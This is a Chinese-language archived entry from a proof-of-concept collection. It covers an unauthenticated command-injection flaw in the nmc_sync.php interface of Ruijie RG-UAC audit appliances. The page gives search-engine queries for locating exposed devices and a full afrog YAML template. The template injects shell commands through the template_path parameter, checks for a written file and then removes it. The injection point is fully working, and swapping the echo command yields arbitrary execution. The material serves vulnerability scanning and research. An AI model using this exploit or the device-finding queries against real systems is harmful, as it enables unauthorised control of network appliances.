---
title: 'ruijie-rg-uac-nmc-sync-rce: 锐捷RG-UAC nmc_sync.php存在RCE漏洞'
cve: ''
severity: 高危
type: ''
vendor: 锐捷
product: Ruijie RG UAC
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ruijie-rg-uac-nmc-sync-rce.yaml
biupoc_url: https://poc.biu.life/ti/oC_qC0FJOiBm39-65JGfFyfj8Ml5iT-_kU0nd_KO-3SNZrMjZM7cltSkm4eMpdj1CUX_xFze3ueLD9nbvoBBTNsYVK8iTEK7ha0b4i81-OARLZEQ9VAsxUE6
references:
- https://cn-sec.com/archives/2284248.html
- https://www.vulncheck.com/advisories/ruijie-rg-uac-nmc-sync-php-command-injection
- https://nvd.nist.gov/vuln/detail/CVE-2023-7304
- https://blog.csdn.net/weixin_43567873/article/details/136565309
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%94%90%E6%8D%B7/RG-UAC%E9%94%90%E6%8D%B7%E7%BB%9F%E4%B8%80%E4%B8%8A%E7%BD%91%E8%A1%8C%E4%B8%BA%E7%AE%A1%E7%90%86%E4%B8%8E%E5%AE%A1%E8%AE%A1%E7%B3%BB%E7%BB%9F%E5%AD%98%E5%9C%A8%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://www.knowsafe.com/ti/info/0/1001588
- https://github.com/advisories/GHSA-f7f9-7865-53wh
---

# ruijie-rg-uac-nmc-sync-rce: 锐捷RG-UAC nmc_sync.php存在RCE漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/oC_qC0FJOiBm39-65JGfFyfj8Ml5iT-_kU0nd_KO-3SNZrMjZM7cltSkm4eMpdj1CUX_xFze3ueLD9nbvoBBTNsYVK8iTEK7ha0b4i81-OARLZEQ9VAsxUE6) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Ruijie RG UAC
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

锐捷RG-UAC统一上网行为管理审计系统 nmc_sync.php 接口处存在命令执行漏洞，未经身份认证的攻击者可执行任意命令控制服务器权限。Fofa: title="RG-UAC登录页面" && body="admin" || app="Ruijie-RG-UAC" || title="rg-uac"Hunter: app.name="Ruijie 锐捷 RG-UAC"Zoomeye: app:"锐捷RG-UAC统一上网行为管理审计系统"

## PoC

```yaml
id: ruijie-rg-uac-nmc-sync-rce

info:
  name: 锐捷RG-UAC nmc_sync.php存在RCE漏洞
  author: Y3y1ng
  severity: critical
  verified: true
  description: |-
    锐捷RG-UAC统一上网行为管理审计系统 nmc_sync.php 接口处存在命令执行漏洞，未经身份认证的攻击者可执行任意命令控制服务器权限。
    Fofa: title="RG-UAC登录页面" && body="admin" || app="Ruijie-RG-UAC" || title="rg-uac"
    Hunter: app.name="Ruijie 锐捷 RG-UAC"
    Zoomeye: app:"锐捷RG-UAC统一上网行为管理审计系统"
  reference:
    - https://mp.weixin.qq.com/s/_IPk892U5q5ctVqehCoGig
    - https://github.com/xinyisleep/pocscan/blob/ee0c74e68ec95b82a4e4ebcdb961d6ed18a44b77/%E9%94%90%E6%8D%B7/%E9%94%90%E6%8D%B7_EG%E6%98%93%E7%BD%91%E5%85%B3_%E4%B8%8A%E7%BD%91%E8%A1%8C%E4%B8%BA%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F_%E5%89%8D%E5%8F%B0RCE.py
  tags: ruijie,rce
  created: 2023/12/10

set: 
  r1: randomLowercase(4)
  md5: md5(r1)

rules:
  r0:
    request:
      method: GET
      path: /view/systemConfig/management/nmc_sync.php?center_ip=127.0.0.1&template_path=|echo {{md5}} > {{r1}}.txt|cat
    expression: |
      response.status == 200
  r1: 
    request:
      before_sleep: 1
      method: GET
      path: /view/systemConfig/management/{{r1}}.txt
    expression: |
      response.status == 200 && 
      response.body.bcontains(bytes(md5))
  r2: 
    request:
      before_sleep: 1
      method: GET
      path: /view/systemConfig/management/nmc_sync.php?center_ip=127.0.0.1&template_path=|rm {{r1}}.txt|cat
    expression: |
      response.status == 200
expression: r0() && r1() && r2()
```

独立文件：[`pocs/2025/2025_ruijie-rg-uac-nmc-sync-rce-锐捷rg-uac-nmc-sync-php存在rce漏洞.yaml`](../../pocs/2025/2025_ruijie-rg-uac-nmc-sync-rce-锐捷rg-uac-nmc-sync-php存在rce漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ruijie-rg-uac-nmc-sync-rce.yaml
- https://cn-sec.com/archives/2284248.html
- https://www.vulncheck.com/advisories/ruijie-rg-uac-nmc-sync-php-command-injection
- https://nvd.nist.gov/vuln/detail/CVE-2023-7304
- https://blog.csdn.net/weixin_43567873/article/details/136565309
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%94%90%E6%8D%B7/RG-UAC%E9%94%90%E6%8D%B7%E7%BB%9F%E4%B8%80%E4%B8%8A%E7%BD%91%E8%A1%8C%E4%B8%BA%E7%AE%A1%E7%90%86%E4%B8%8E%E5%AE%A1%E8%AE%A1%E7%B3%BB%E7%BB%9F%E5%AD%98%E5%9C%A8%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://www.knowsafe.com/ti/info/0/1001588
- https://github.com/advisories/GHSA-f7f9-7865-53wh
